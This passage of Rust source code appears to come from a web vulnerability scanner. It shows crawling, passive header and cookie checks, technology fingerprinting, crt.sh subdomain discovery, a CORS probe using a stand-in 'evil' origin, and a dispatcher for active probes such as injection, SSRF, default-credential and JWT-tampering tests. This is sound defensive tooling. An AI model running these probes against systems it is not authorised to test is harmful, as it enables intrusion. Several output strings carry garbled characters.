        urls.extend(discover_embedded_routes(&body, &asset_url, base_url));
        if urls.len() >= 120 {
            break;
        }
    }

    dedupe_urls(urls)
}

fn resolve_discovered_url(raw: &str, page_url: &Url, base_url: &Url) -> Option<Url> {
    let raw = raw.trim();
    if raw.len() < 2
        || raw.starts_with("//")
        || raw.starts_with("data:")
        || raw.starts_with("mailto:")
    {
        return None;
    }
    let Ok(mut url) = (if raw.starts_with("http://") || raw.starts_with("https://") {
        Url::parse(raw)
    } else {
        page_url.join(raw)
    }) else {
        return None;
    };
    url.set_fragment(None);
    if same_origin(&url, base_url) && should_crawl_url(&url) {
        Some(url)
    } else {
        None
    }
}

fn should_crawl_url(url: &Url) -> bool {
    matches!(url.scheme(), "http" | "https")
        && !is_static_asset_path(url.path())
        && !url.path().contains("/_next/static/")
        && !url.path().contains("/static/")
        && !url.path().contains("/assets/")
}

fn is_static_asset_path(path: &str) -> bool {
    let lower = path.to_lowercase();
    let Some(ext) = lower.rsplit('.').next() else {
        return false;
    };
    matches!(
        ext,
        "css"
            | "js"
            | "mjs"
            | "map"
            | "png"
            | "jpg"
            | "jpeg"
            | "gif"
            | "webp"
            | "avif"
            | "svg"
            | "ico"
            | "woff"
            | "woff2"
            | "ttf"
            | "eot"
            | "mp4"
            | "webm"
            | "mp3"
            | "pdf"
            | "zip"
            | "gz"
            | "br"
    )
}

fn is_javascript_asset(url: &Url) -> bool {
    let path = url.path().to_lowercase();
    path.ends_with(".js") || path.ends_with(".mjs")
}

fn html_unescape(value: &str) -> String {
    value
        .replace("&amp;", "&")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
}

fn dedupe_urls(urls: Vec<Url>) -> Vec<Url> {
    let mut seen = HashSet::new();
    urls.into_iter()
        .filter(|url| seen.insert(url.to_string()))
        .collect()
}

fn evaluate_passive_rules(page: &PageSnapshot, rules: &RuleSet) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    for rule in rules
        .rules
        .iter()
        .filter(|rule| rule.enabled && rule.mode == RuleMode::Passive)
    {
        match rule.check.as_str() {
            "missing_header" => check_missing_header(page, rule, &mut findings),
            "server_header" => check_header_disclosure(page, rule, "server", &mut findings),
            "powered_by_header" => {
                check_header_disclosure(page, rule, "x-powered-by", &mut findings)
            }
            "missing_cookie_flag" => check_cookie_flags(page, rule, &mut findings),
            "form_missing_csrf" => check_form_csrf(page, rule, &mut findings),
            "password_over_http" => check_password_over_http(page, rule, &mut findings),
            "mixed_content" => check_mixed_content(page, rule, &mut findings),
            "information_disclosure" => check_information_disclosure(page, rule, &mut findings),
            "directory_listing" => check_directory_listing(page, rule, &mut findings),
            "disclose_header" => {
                if let Some(header) = rule.params.get("header").and_then(|v| v.as_str()) {
                    check_header_disclosure(page, rule, header, &mut findings);
                }
            }
            "cors_wildcard" => check_cors_wildcard(page, rule, &mut findings),
            "session_in_url" => check_session_in_url(page, rule, &mut findings),
            "cache_no_store_missing" => check_cache_no_store(page, rule, &mut findings),
            "html_comment" => check_html_comment(page, rule, &mut findings),
            "private_ip_disclosure" => check_private_ip_disclosure(page, rule, &mut findings),
            "subdomain_takeover_detect" => {
                check_subdomain_takeover_passive(page, rule, &mut findings)
            }
            "jwt_storage_detect" => check_jwt_storage_detect(page, rule, &mut findings),
            "csp_unsafe" => check_csp_unsafe(page, rule, &mut findings),
            "sri_missing" => check_sri_missing(page, rule, &mut findings),
            "sourcemap_exposed" => check_sourcemap_exposed(page, rule, &mut findings),
            "debug_mode" => check_debug_mode(page, rule, &mut findings),
            "cors_null_passive" => check_cors_null_passive(page, rule, &mut findings),
            "email_disclosure" => check_email_disclosure(page, rule, &mut findings),
            "internal_path_disclosure" => check_internal_path_disclosure(page, rule, &mut findings),
            _ => {}
        }
    }

    findings
}

/// Best-effort naive root-domain guess (last two labels). Doesn't consult a
/// public-suffix list, so it's wrong for multi-part TLDs like "co.uk" — an
/// accepted limitation for a best-effort discovery feature.
fn root_domain_guess(host: &str) -> String {
    let parts: Vec<&str> = host.split('.').collect();
    if parts.len() <= 2 {
        host.to_string()
    } else {
        parts[parts.len() - 2..].join(".")
    }
}

/// Passive subdomain discovery via certificate-transparency logs (crt.sh).
/// Uses a fresh, minimal HTTP client — deliberately NOT the scan's configured
/// client, since that one carries the target's auth headers (Authorization/
/// Cookie), which must never be sent to a third-party service. Best-effort:
/// any failure or timeout just yields an empty list without affecting the
/// rest of the scan.
async fn discover_subdomains_via_crt(host: &str) -> Vec<String> {
    let root = root_domain_guess(host);
    let query_url = format!("https://crt.sh/?q=%.{root}&output=json");

    let Ok(client) = Client::builder()
        .timeout(Duration::from_secs(6))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .build()
    else {
        return Vec::new();
    };

    let Ok(Ok(response)) =
        tokio::time::timeout(Duration::from_secs(8), client.get(&query_url).send()).await
    else {
        return Vec::new();
    };
    let Ok(Ok(text)) = tokio::time::timeout(Duration::from_secs(8), response.text()).await else {
        return Vec::new();
    };
    let Ok(entries) = serde_json::from_str::<Vec<serde_json::Value>>(&text) else {
        return Vec::new();
    };

    let mut names: HashSet<String> = HashSet::new();
    for entry in entries {
        if let Some(name_value) = entry.get("name_value").and_then(|v| v.as_str()) {
            for line in name_value.split('\n') {
                let candidate = line.trim().trim_start_matches("*.").to_lowercase();
                if !candidate.is_empty() && candidate.contains('.') && candidate != host {
                    names.insert(candidate);
                }
            }
        }
    }

    let mut list: Vec<String> = names.into_iter().collect();
    list.sort();
    list.truncate(200);
    list
}

/// Attack-surface fingerprinting derived entirely from already-crawled page data
/// (no extra requests): CMS/framework asset paths, JS library signatures, meta
/// generator tags, and session-cookie naming conventions. Accumulates into a
/// scan-wide map (technology -> first URL observed) rather than emitting a
/// finding per page.
fn detect_tech_signals(
    page: &PageSnapshot,
    detected: &mut std::collections::BTreeMap<String, String>,
) {
    let body_lower = page.body.to_lowercase();

    let mut record = |name: String| {
        detected.entry(name).or_insert_with(|| page.url.to_string());
    };

    if let Some(server) = header_value(&page.headers, "server") {
        if !server.trim().is_empty() {
            record(format!("Server: {server}"));
        }
    }
    if let Some(powered) = header_value(&page.headers, "x-powered-by") {
        if !powered.trim().is_empty() {
            record(format!("X-Powered-By: {powered}"));
        }
    }

    if let Some(gen_idx) = body_lower.find("name=\"generator\"") {
        let window_end = (gen_idx + 300).min(body_lower.len());
        let window = &body_lower[gen_idx..window_end];
        if let Some(c_idx) = window.find("content=") {
            let after = &window[c_idx + 8..];
            if let Some(quote) = after.chars().next().filter(|c| *c == '"' || *c == '\'') {
                if let Some(end_rel) = after[quote.len_utf8()..].find(quote) {
                    let value = after[quote.len_utf8()..quote.len_utf8() + end_rel].trim();
                    if !value.is_empty() {
                        record(format!("Generator: {value}"));
                    }
                }
            }
        }
    }

    let path_sigs: &[(&str, &str)] = &[
        ("/wp-content/", "WordPress"),
        ("/wp-includes/", "WordPress"),
        ("wp-json", "WordPress (REST API)"),
        ("/sites/default/", "Drupal"),
        ("/media/com_", "Joomla"),
        ("/_next/", "Next.js"),
        ("/static/js/main.", "Create React App"),
        ("/umbraco/", "Umbraco"),
        ("/typo3", "TYPO3"),
        ("cdn.shopify.com", "Shopify"),
        ("/cgi-bin/", "CGI"),
    ];
    for (sig, name) in path_sigs {
        if body_lower.contains(sig) {
            record((*name).to_string());
        }
    }

    let js_sigs: &[(&str, &str)] = &[
        ("react-dom", "React"),
        ("ng-version", "Angular"),
        ("vue.js", "Vue.js"),
        ("__next_data__", "Next.js"),
        ("jquery", "jQuery"),
        ("bootstrap", "Bootstrap"),
        ("laravel", "Laravel"),
    ];
    for (sig, name) in js_sigs {
        if body_lower.contains(sig) {
            record((*name).to_string());
        }
    }

    if let Some(set_cookie) = header_value(&page.headers, "set-cookie") {
        let cookie_lower = set_cookie.to_lowercase();
        let cookie_sigs: &[(&str, &str)] = &[
            ("phpsessid", "PHP"),
            ("jsessionid", "Java (JSP/Servlet)"),
            ("laravel_session", "Laravel"),
            ("connect.sid", "Express/Node.js"),
            ("asp.net_sessionid", "ASP.NET"),
            ("django", "Django"),
        ];
        for (sig, name) in cookie_sigs {
            if cookie_lower.contains(sig) {
                record((*name).to_string());
            }
        }
    }
}

fn check_missing_header(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let Some(header) = rule.params.get("header").and_then(|value| value.as_str()) else {
        return;
    };
    let only_https = rule
        .params
        .get("onlyHttps")
        .and_then(|value| value.as_bool())
        .unwrap_or(false);
    if only_https && page.url.scheme() != "https" {
        return;
    }

    if header_value(&page.headers, header).is_none() {
        findings.push(finding(
            rule,
            &page.url,
            Some(header.to_string()),
            "response header",
            format!("Response does not include the {header} header."),
        ));
    }
}

fn check_header_disclosure(
    page: &PageSnapshot,
    rule: &Rule,
    header: &str,
    findings: &mut Vec<ScanFinding>,
) {
    if let Some(value) = header_value(&page.headers, header) {
        findings.push(finding(
            rule,
            &page.url,
            Some(header.to_string()),
            "response header",
            format!("{header}: {}", sample(&value, 160)),
        ));
    }
}

fn check_cookie_flags(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    for value in page.headers.get_all(SET_COOKIE).iter() {
        let Ok(cookie) = value.to_str() else {
            continue;
        };
        let lower = cookie.to_lowercase();
        let cookie_name = cookie.split('=').next().unwrap_or("cookie").trim();
        let mut missing = Vec::new();

        if !lower.contains("httponly") {
            missing.push("HttpOnly");
        }
        if page.url.scheme() == "https" && !lower.contains("secure") {
            missing.push("Secure");
        }
        if !lower.contains("samesite") {
            missing.push("SameSite");
        }

        if !missing.is_empty() {
            findings.push(finding(
                rule,
                &page.url,
                Some(cookie_name.to_string()),
                "set-cookie header",
                format!("Cookie {cookie_name} is missing {}.", missing.join(", ")),
            ));
        }
    }
}

fn check_form_csrf(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    // Skip if the page uses a global meta/JS-level CSRF token (Angular, Rails, Django SPA, etc.)
    let body_lower = page.body.to_lowercase();
    let has_global_csrf = body_lower.contains("name=\"csrf-token\"")
        || body_lower.contains("name=\"x-csrf-token\"")
        || body_lower.contains("csrfmiddlewaretoken")
        || body_lower.contains("ng-csrf");
    if has_global_csrf {
        return;
    }

    for form in &page.forms {
        if form.method.eq_ignore_ascii_case("post") && !form.has_csrf_token {
            findings.push(finding(
                rule,
                &page.url,
                Some(form.action.clone()),
                "html form",
                "POST form does not include an input whose name resembles a CSRF token."
                    .to_string(),
            ));
        }
    }
}

fn check_password_over_http(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if page.url.scheme() != "http" {
        return;
    }

    for form in &page.forms {
        if form.has_password {
            findings.push(finding(
                rule,
                &page.url,
                Some(form.action.clone()),
                "html form",
                "Password input is present on an HTTP page.".to_string(),
            ));
        }
    }
}

fn check_mixed_content(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if page.url.scheme() != "https" {
        return;
    }

    for asset in &page.assets {
        if asset.starts_with("http://") {
            findings.push(finding(
                rule,
                &page.url,
                Some(asset.clone()),
                "html asset",
                format!("HTTPS page references insecure asset {asset}."),
            ));
        }
    }
}

fn check_information_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let lower_body = page.body.to_lowercase();
    let patterns = rule
        .params
        .get("patterns")
        .and_then(|value| value.as_array())
        .into_iter()
        .flatten()
        .filter_map(|value| value.as_str());

    for pattern in patterns {
        if let Some(index) = lower_body.find(&pattern.to_lowercase()) {
            let start = index.saturating_sub(50);
            let end = (index + pattern.len() + 80).min(page.body.len());
            findings.push(finding(
                rule,
                &page.url,
                Some(pattern.to_string()),
                "response body",
                sample(&page.body[start..end], 180),
            ));
            break;
        }
    }
}

fn check_directory_listing(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let lower = page.body.to_lowercase();
    let title = page.title.to_lowercase();
    if title.starts_with("index of /") || lower.contains("<title>index of /") {
        findings.push(finding(
            rule,
            &page.url,
            None,
            "response body",
            "Page looks like an auto-generated directory index.".to_string(),
        ));
    }
}

fn check_cors_wildcard(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let acao = match header_value(&page.headers, "access-control-allow-origin") {
        Some(v) => v,
        None => return,
    };
    if acao.trim() != "*" {
        return;
    }
    let with_creds = header_value(&page.headers, "access-control-allow-credentials")
        .map(|v| v.trim().eq_ignore_ascii_case("true"))
        .unwrap_or(false);
    let evidence = if with_creds {
        "Access-Control-Allow-Origin: * combined with Access-Control-Allow-Credentials: true Ã¢â‚¬â€ any origin can make credentialed cross-origin requests.".to_string()
    } else {
        "Access-Control-Allow-Origin: * Ã¢â‚¬â€ any origin may read this response.".to_string()
    };
    findings.push(finding(rule, &page.url, None, "response header", evidence));
}

fn check_session_in_url(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let session_names = [
        "sessionid",
        "jsessionid",
        "phpsessid",
        "aspsessionid",
        "cfid",
        "cftoken",
        "sid",
        "sessid",
        "session_id",
        "sesskey",
    ];
    for (key, _) in page.url.query_pairs() {
        let lower = key.to_lowercase();
        if session_names.iter().any(|s| lower.contains(s)) {
            findings.push(finding(
                rule,
                &page.url,
                Some(key.to_string()),
                "url query parameter",
                format!("Session identifier '{key}' transmitted in URL Ã¢â‚¬â€ visible in access logs, Referer headers, and browser history."),
            ));
            return;
        }
    }
}

fn check_cache_no_store(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let body_lower = page.body.to_lowercase();
    let sets_cookie = page.headers.get(SET_COOKIE).is_some();
    let has_sensitive = sets_cookie
        || page.forms.iter().any(|f| f.has_password)
        || body_lower.contains("logout")
        || body_lower.contains("log out")
        || body_lower.contains("sign out")
        || body_lower.contains("signout")
        || body_lower.contains("dashboard")
        || body_lower.contains("account settings")
        || body_lower.contains("my profile")
        || body_lower.contains("my account")
        || body_lower.contains("welcome back")
        || body_lower.contains("your orders")
        || body_lower.contains("your account")
        || body_lower.contains("invoice")
        || body_lower.contains("billing")
        || body_lower.contains("subscription")
        || body_lower.contains("payment")
        || body_lower.contains("transaction");
    if !has_sensitive {
        return;
    }
    let cc = header_value(&page.headers, "cache-control")
        .unwrap_or_default()
        .to_lowercase();
    if !cc.contains("no-store") && !cc.contains("private") {
        let evidence = if cc.is_empty() {
            "Cache-Control header absent on page with authenticated content.".to_string()
        } else {
            format!("Cache-Control: {cc} Ã¢â‚¬â€ does not include no-store or private.")
        };
        findings.push(finding(
            rule,
            &page.url,
            Some("cache-control".to_string()),
            "response header",
            evidence,
        ));
    }
}

fn check_html_comment(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    let patterns: Vec<&str> = rule
        .params
        .get("patterns")
        .and_then(|v| v.as_array())
        .into_iter()
        .flatten()
        .filter_map(|v| v.as_str())
        .collect();
    if patterns.is_empty() {
        return;
    }
    let body = &page.body;
    let mut pos = 0;
    while let Some(rel_start) = body[pos..].find("<!--") {
        let abs_start = pos + rel_start;
        let search_from = abs_start + 4;
        if search_from >= body.len() {
            break;
        }
        if let Some(rel_end) = body[search_from..].find("-->") {
            let abs_end = search_from + rel_end + 3;
            let comment = &body[abs_start..abs_end];
            let lower = comment.to_lowercase();
            for pattern in &patterns {
                if lower.contains(&pattern.to_lowercase()) {
                    findings.push(finding(
                        rule,
                        &page.url,
                        Some((*pattern).to_string()),
                        "html comment",
                        sample(comment, 200),
                    ));
                    return;
                }
            }
            pos = abs_end;
        } else {
            break;
        }
    }
}

fn check_private_ip_disclosure(page: &PageSnapshot, rule: &Rule, findings: &mut Vec<ScanFinding>) {
    if let Some((ip, snippet)) = find_private_ip_in_body(&page.body) {
        findings.push(finding(rule, &page.url, Some(ip), "response body", snippet));
    }
}

fn find_private_ip_in_body(body: &str) -> Option<(String, String)> {
    // Split on everything that can't be part of an IPv4 address, giving us clean tokens
    for token in body.split(|c: char| c != '.' && !c.is_ascii_digit()) {
        if token.matches('.').count() != 3 || token.is_empty() {
            continue;
        }
        if let Ok(ip) = token.parse::<std::net::Ipv4Addr>() {
            let [a, b, ..] = ip.octets();
            let is_private = a == 10
                || (a == 172 && (16..=31).contains(&b))
                || (a == 192 && b == 168)
                || a == 127
                || (a == 169 && b == 254);
            if is_private {
                if let Some(pos) = body.find(token) {
                    let start = pos.saturating_sub(40);
                    let end = (pos + token.len() + 60).min(body.len());
                    return Some((token.to_string(), sample(&body[start..end], 140)));
                }
            }
        }
    }
    None
}

struct ActiveCheckContext<'a> {
    client: &'a Client,
    base_url: &'a Url,
    crawled_urls: &'a [Url],
    form_actions: &'a [Url],
    form_probes: &'a [FormProbe],
    rules: &'a RuleSet,
    max_body_bytes: usize,
    active_rule_timeout_secs: u64,
    pages_total: usize,
    has_auth_context: bool,
}

/// How many active rules run concurrently. Kept lower than the crawl's
/// concurrency (8) since each active rule can itself issue dozens of requests
/// against the target, so this bounds the worst-case simultaneous request burst.
const ACTIVE_CHECK_CONCURRENCY: usize = 4;

async fn run_active_checks<F, Fut>(
    context: ActiveCheckContext<'_>,
    mut on_progress: F,
) -> Vec<ScanFinding>
where
    F: FnMut(ScanProgressEvent) -> Fut,
    Fut: Future<Output = ()>,
{
    let active_rules: Vec<&Rule> = context
        .rules
        .rules
        .iter()
        .filter(|rule| rule.enabled && rule.mode == RuleMode::Active)
        .collect();
    let total = active_rules.len();
    let timeout_secs = context.active_rule_timeout_secs.max(5);
    let mut findings = Vec::new();

    if total == 0 {
        return findings;
    }

    let client = context.client;
    let base_url = context.base_url;
    let crawled_urls = context.crawled_urls;
    let form_actions = context.form_actions;
    let form_probes = context.form_probes;
    let max_body_bytes = context.max_body_bytes;
    let has_auth_context = context.has_auth_context;

    type ActiveRuleTask<'a> = futures::future::BoxFuture<
        'a,
        (
            String,
            String,
            std::result::Result<Vec<ScanFinding>, tokio::time::error::Elapsed>,
        ),
    >;

    // Built as an explicit Vec of boxed futures (rather than `.map(closure)`)
    // to sidestep an HRTB inference issue where a closure returning a future
    // that borrows its argument fails to type-check as generally as needed.
    let task_futures: Vec<ActiveRuleTask<'_>> = active_rules
        .into_iter()
        .map(|rule| {
            let check_name = rule.check.clone();
            let rule_title = rule.title.clone();
            Box::pin(async move {
                let result = timeout(
                    Duration::from_secs(timeout_secs),
                    run_active_rule(
                        client,
                        base_url,
                        crawled_urls,
                        form_actions,
                        form_probes,
                        rule,
                        max_body_bytes,
                        has_auth_context,
                    ),
                )
                .await;
                (check_name, rule_title, result)
            }) as futures::future::BoxFuture<'_, _>
        })
        .collect();

    let mut stream = stream::iter(task_futures).buffer_unordered(ACTIVE_CHECK_CONCURRENCY);

    let mut completed = 0usize;
    while let Some((check_name, rule_title, result)) = stream.next().await {
        completed += 1;
        match result {
            Ok(mut rule_findings) => findings.append(&mut rule_findings),
            Err(_) => {
                tracing::warn!(
                    check = %check_name,
                    rule = %rule_title,
                    timeout_secs,
                    "active check timed out"
                );
            }
        }

        on_progress(ScanProgressEvent {
            phase: format!("active:{check_name}"),
            percent: active_rule_percent(completed, total),
            pages_seen: context.crawled_urls.len(),
            pages_total: context.pages_total,
            message: format!("Active check {completed}/{total}: {check_name}"),
        })
        .await;
    }

    findings
}

fn active_rule_percent(current: usize, total: usize) -> i32 {
    let total = total.max(1);
    (75 + (((current as f32 / total as f32) * 18.0).round() as i32)).clamp(75, 93)
}

async fn run_active_rule(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    form_actions: &[Url],
    form_probes: &[FormProbe],
    rule: &Rule,
    max_body_bytes: usize,
    has_auth_context: bool,
) -> Vec<ScanFinding> {
    match rule.check.as_str() {
        "well_known_exposure" => {
            check_well_known_exposures(client, base_url, rule, max_body_bytes).await
        }
        "robots_sensitive_paths" => check_robots(client, base_url, rule, max_body_bytes)
            .await
            .into_iter()
            .collect(),
        "security_txt" => check_security_txt(client, base_url, rule, max_body_bytes)
            .await
            .into_iter()
            .collect(),
        "http_method_probe" => check_http_methods(client, base_url, rule).await,
        "cors_origin_reflect" => check_cors_reflect(client, base_url, rule)
            .await
            .into_iter()
            .collect(),
        "open_redirect_probe" => check_open_redirect(client, base_url, crawled_urls, rule)
            .await
            .into_iter()
            .collect(),
        "sql_error_probe" => {
            check_sql_error_probe(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "reflected_xss_probe" => {
            check_reflected_xss(
                client,
                base_url,
                crawled_urls,
                form_probes,
                rule,
                max_body_bytes,
            )
            .await
        }
        "path_traversal_probe" => {
            check_path_traversal(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "ssrf_probe" => check_ssrf(client, base_url, crawled_urls, rule, max_body_bytes).await,
        "xxe_probe" => check_xxe(client, base_url, crawled_urls, rule, max_body_bytes).await,
        "idor_probe" => {
            check_idor(client, crawled_urls, rule, max_body_bytes, has_auth_context).await
        }
        "rate_limit_probe" => check_rate_limiting(client, base_url, crawled_urls, rule).await,
        "cmd_injection_probe" => {
            check_cmd_injection(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "ssti_probe" => check_ssti(client, base_url, crawled_urls, rule, max_body_bytes).await,
        "stored_xss_probe" => {
            check_stored_xss(
                client,
                base_url,
                crawled_urls,
                form_actions,
                rule,
                max_body_bytes,
            )
            .await
        }
        "jwt_weak_probe" => {
            check_jwt_weak(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "graphql_probe" => check_graphql(client, base_url, rule, max_body_bytes).await,
        "backup_file_probe" => check_backup_files(client, base_url, rule, max_body_bytes).await,
        "nosql_inject_probe" => {
            check_nosql_inject(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "crlf_inject_probe" => check_crlf_inject(client, base_url, crawled_urls, rule).await,
        "host_header_inject_probe" => {
            check_host_header_inject(client, base_url, rule, max_body_bytes).await
        }
        "ssi_inject_probe" => {
            check_ssi_inject(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "ldap_inject_probe" => {
            check_ldap_inject(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "default_creds_probe" => check_default_creds(client, base_url, rule, max_body_bytes).await,
        "el_inject_probe" => {
            check_el_inject(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "cors_null_probe" => check_cors_null_active(client, base_url, crawled_urls, rule).await,
        "verb_tamper_probe" => check_verb_tamper(client, base_url, crawled_urls, rule).await,
        "file_upload_probe" => {
            check_file_upload(
                client,
                base_url,
                crawled_urls,
                form_actions,
                rule,
                max_body_bytes,
            )
            .await
        }
        "prototype_pollution_probe" => {
            check_prototype_pollution(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        "http_smuggling_probe" => check_http_smuggling(client, base_url, rule).await,
        "path_auth_bypass_probe" => {
            check_path_auth_bypass(client, base_url, rule, max_body_bytes).await
        }
        "mass_assignment_probe" => {
            check_mass_assignment(
                client,
                base_url,
                crawled_urls,
                form_actions,
                rule,
                max_body_bytes,
            )
            .await
        }
        "jwt_role_tamper_probe" => {
            check_jwt_role_tamper(client, base_url, crawled_urls, rule, max_body_bytes).await
        }
        _ => vec![],
    }
}

async fn check_well_known_exposures(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();
    let paths = rule
        .params
        .get("paths")
        .and_then(|value| value.as_array())
        .into_iter()
        .flatten()
        .filter_map(|value| value.as_str());

    for path in paths {
        let Ok(url) = base_url.join(path) else {
            continue;
        };
        let Ok(response) = client.get(url.clone()).send().await else {
            continue;
        };
        let status = response.status();
        let headers = response.headers().clone();
        let Ok(bytes) = response.bytes().await else {
            continue;
        };
        let body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();

        if status.is_success() && exposure_signal(path, &body, &headers) {
            let mut exposure = finding(
                rule,
                &url,
                Some(path.to_string()),
                "active probe",
                format!(
                    "GET {path} returned {} and matched sensitive-file signatures.",
                    status.as_u16()
                ),
            );
            set_http_evidence(
                &mut exposure,
                "GET",
                &url,
                None,
                status.as_u16(),
                &headers,
                &body,
            );
            findings.push(exposure);
        }
    }

    findings
}

async fn check_robots(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Option<ScanFinding> {
    let url = base_url.join("/robots.txt").ok()?;
    let response = client.get(url.clone()).send().await.ok()?;
    let status = response.status().as_u16();
    let headers = response.headers().clone();
    if !response.status().is_success() {
        return None;
    }

    let bytes = response.bytes().await.ok()?;
    let body_str = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();
    let body = body_str.to_lowercase();
    let sensitive = [
        "/admin", "/backup", "/config", "/private", "/.git", "/db", "/sql",
    ];
    let matched = sensitive.iter().find(|needle| body.contains(*needle))?;

    let mut robots_finding = finding(
        rule,
        &url,
        Some((*matched).to_string()),
        "active probe",
        format!("robots.txt references a potentially sensitive path containing {matched}."),
    );
    set_http_evidence(
        &mut robots_finding,
        "GET",
        &url,
        None,
        status,
        &headers,
        &body_str,
    );
    Some(robots_finding)
}

async fn check_security_txt(
    client: &Client,
    base_url: &Url,
    rule: &Rule,
    max_body_bytes: usize,
) -> Option<ScanFinding> {
    let url = base_url.join("/.well-known/security.txt").ok()?;
    let response = client.get(url.clone()).send().await.ok()?;
    let status = response.status().as_u16();
    let headers = response.headers().clone();
    let mut body = String::new();
    if response.status().is_success() {
        let bytes = response.bytes().await.ok()?;
        body = String::from_utf8_lossy(&bytes[..bytes.len().min(max_body_bytes)]).to_string();
        if body.to_lowercase().contains("contact:") {
            return None;
        }
    }

    let mut security_txt_finding = finding(
        rule,
        &url,
        Some("/.well-known/security.txt".to_string()),
        "active probe",
        "No valid security.txt contact metadata was detected.".to_string(),
    );
    set_http_evidence(
        &mut security_txt_finding,
        "GET",
        &url,
        None,
        status,
        &headers,
        &body,
    );
    Some(security_txt_finding)
}

async fn check_http_methods(client: &Client, base_url: &Url, rule: &Rule) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    if let Ok(response) = client
        .request(
            Method::from_bytes(b"TRACE").expect("TRACE is a valid method"),
            base_url.clone(),
        )
        .send()
        .await
    {
        let status = response.status().as_u16();
        let headers = response.headers().clone();
        let body = response_text(response, 2000).await;
        if status == 200 {
            findings.push(finding(
                rule,
                base_url,
                Some("TRACE".to_string()),
                "active probe",
                format!(
                    "TRACE {base_url} returned HTTP 200 Ã¢â‚¬â€ enables Cross-Site Tracing (XST)."
                ),
            ));
        }
        if status == 200 {
            if let Some(finding) = findings.last_mut() {
                set_http_evidence(finding, "TRACE", base_url, None, status, &headers, &body);
            }
        }
    }

    if let Ok(response) = client
        .request(Method::OPTIONS, base_url.clone())
        .send()
        .await
    {
        let status = response.status().as_u16();
        let headers = response.headers().clone();
        if let Some(allow) = header_value(&headers, "allow") {
            let upper = allow.to_uppercase();
            let dangerous: Vec<&str> = ["PUT", "DELETE", "CONNECT"]
                .iter()
                .copied()
                .filter(|m| upper.contains(m))
                .collect();
            if !dangerous.is_empty() {
                let body = response_text(response, 2000).await;
                findings.push(finding(
                    rule,
                    base_url,
                    Some("Allow".to_string()),
                    "active probe",
                    format!(
                        "OPTIONS returned Allow: {allow} Ã¢â‚¬â€ dangerous methods present: {}.",
                        dangerous.join(", ")
                    ),
                ));
                if let Some(finding) = findings.last_mut() {
                    set_http_evidence(finding, "OPTIONS", base_url, None, status, &headers, &body);
                }
            }
        }
    }

    findings
}

async fn check_cors_reflect(client: &Client, base_url: &Url, rule: &Rule) -> Option<ScanFinding> {
    let probe_origin = "https://evil.rulescan-probe.invalid";
    let response = client
        .get(base_url.clone())
        .header("Origin", probe_origin)
        .send()
        .await
        .ok()?;

    let status = response.status().as_u16();
    let headers = response.headers().clone();
    let acao = header_value(&headers, "access-control-allow-origin")?;
    if !acao.trim().eq_ignore_ascii_case(probe_origin) {
        return None;
    }

    let with_creds = header_value(&headers, "access-control-allow-credentials")
        .map(|v| v.trim().eq_ignore_ascii_case("true"))
        .unwrap_or(false);

    let body = response_text(response, 2000).await;
    let mut cors_finding = finding(
        rule,
        base_url,
        None,
        "active probe",
        format!(
            "Probe origin ({probe_origin}) reflected in ACAO: {acao}{}.",
            if with_creds {
                " with ACAC: true Ã¢â‚¬â€ credential leakage risk"
            } else {
                ""
            }
        ),
    );
    cors_finding.evidence_request = Some(format!("GET {base_url}\nOrigin: {probe_origin}"));
    cors_finding.evidence_response = Some(format_probe_response(status, &headers, &body, 2000));
    Some(cors_finding)
}

